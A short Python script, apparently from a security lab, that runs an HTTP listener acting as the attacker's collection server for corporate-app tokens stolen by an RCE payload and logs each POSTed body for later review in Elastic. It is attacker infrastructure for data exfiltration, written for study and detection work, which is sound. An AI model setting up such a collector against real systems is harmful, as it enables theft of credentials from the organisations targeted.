#!/usr/bin/env python3
"""
Minimal HTTP listener that plays the role of the "home" server the
RCE payload exfiltrates the stolen corporate-app token to (stage 4 of
the attack chain). Anything POSTed here is appended to a log file so
it can be tailed by Elastic later (and read by hand during the lab).

Not meant to be hardened: it is intentionally the attacker's own
infrastructure, not a target.
"""
import http.server
import datetime
import os

LOG_PATH = "/opt/attacker-tools/exfiltrated_tokens.log"
PORT = 8000


class ExfilHandler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        line = f"{datetime.datetime.utcnow().isoformat()}Z\tsrc={self.client_address[0]}\t{body}\n"
        os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)
        with open(LOG_PATH, "a") as f:
            f.write(line)
        print(line, end="")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        # Keep journald output limited to the POST bodies above.
        pass


if __name__ == "__main__":
    server = http.server.HTTPServer(("0.0.0.0", PORT), ExfilHandler)
    server.serve_forever()
